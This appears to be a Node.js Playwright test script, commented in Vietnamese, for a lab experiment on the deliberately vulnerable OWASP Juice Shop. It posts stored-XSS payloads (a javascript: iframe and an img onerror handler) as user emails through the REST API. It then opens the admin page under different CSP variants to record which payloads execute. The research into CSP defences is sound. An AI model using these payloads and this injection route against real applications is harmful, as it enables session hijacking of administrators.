'use strict';
/**
 * Thí nghiệm 1b: Persisted (stored) XSS — sink email người dùng ở trang
 * /#/administration (Angular bypassSecurityTrustHtml). Payload được lưu qua
 * REST API POST /api/Users (bỏ qua kiểm tra phía client), rồi quản trị viên
 * mở trang quản trị dưới từng biến thể CSP.
 *
 * Chỉ chạy với Juice Shop THẬT (không có ở chế độ MOCK).
 */
const path = require('path');
const pw = require('@playwright/test');
const H = require('../lib/harness');
const { selectVariants } = require('../lib/variants');
const { MOCK } = require('../lib/target');
const { J } = require('../lib/payloads');

const ADMIN_EMAIL = process.env.JS_ADMIN_EMAIL || 'admin@juice-sh.op';
const ADMIN_PASS = process.env.JS_ADMIN_PASSWORD || 'admin123';
const STORED = [
  { id: 'U1', cat: 'H3 javascript: URL', html: `<iframe src="javascript:${J('U1')}">` },
  { id: 'U2', cat: 'H4 event handler', html: `<img src=x onerror="${J('U2')}">` },
];

(async () => {
  if (MOCK) { console.log('Bỏ qua: cần Juice Shop thật.'); return; }
  const api = await pw.request.newContext({ baseURL: H.BASE_URL });
  const stamp = Date.now();
  const created = [];
  for (const p of STORED) {
    const r = await api.post('/api/Users', { data: { email: `${p.html}<!--${stamp}-->`, password: 'Lab-Passw0rd!', passwordRepeat: 'Lab-Passw0rd!' } });
    created.push({ id: p.id, status: r.status() });
  }
  const login = await api.post('/rest/user/login', { data: { email: ADMIN_EMAIL, password: ADMIN_PASS } });
  const token = (await login.json().catch(() => ({}))).authentication?.token;
  if (!token) { console.error('Không đăng nhập được tài khoản quản trị lab — kiểm tra JS_ADMIN_EMAIL/JS_ADMIN_PASSWORD'); process.exit(1); }

  const rows = [];
  const versions = {};
  await Promise.all(H.BROWSERS.map(async name => {
    const { browser, version } = await H.launch(name);
    versions[name] = version;
    for (const v of selectVariants(process.env.VARIANTS)) {
      const log = {};
      const ctx = await H.newContext(browser, v, log);
      await ctx.addCookies([{ name: 'token', value: token, url: H.BASE_URL }]);
      await ctx.addInitScript(t => { try { localStorage.setItem('token', t); } catch (_) {} }, token);
      const page = await ctx.newPage();
      await page.goto(`${H.BASE_URL}/#/administration`, { waitUntil: 'load' }).catch(() => {});
      await page.waitForSelector('app-administration mat-table, app-administration mat-row', { timeout: 15000 }).catch(() => {});
      await H.sleep(2500);
      const st = await H.readState(page);
      for (const p of STORED) {
        rows.push({ browser: name, version, variant: v.id, sink: 'S3', payload: p.id, category: p.cat,
          success: st.hits.includes(p.id), violations: st.violations.length,
          directives: [...new Set(st.violations.map(x => x.directive))].join(' ') });
      }
      await H.dismissDialogs(page);
      await H.readState(page);
      await page.screenshot({ path: path.join(H.SHOTS, `persisted_admin_${v.id}_${name}.png`) }).catch(() => {});
      console.log(`${name} ${v.id}: thực thi = [${[...new Set(st.hits)].join(', ')}]`);
      await ctx.close();
    }
    await browser.close();
  }));
  H.writeJson('persisted-xss.json', { meta: { testedAt: new Date().toISOString(), versions, created }, rows });
  H.writeCsv('persisted-xss.csv', rows);
})();
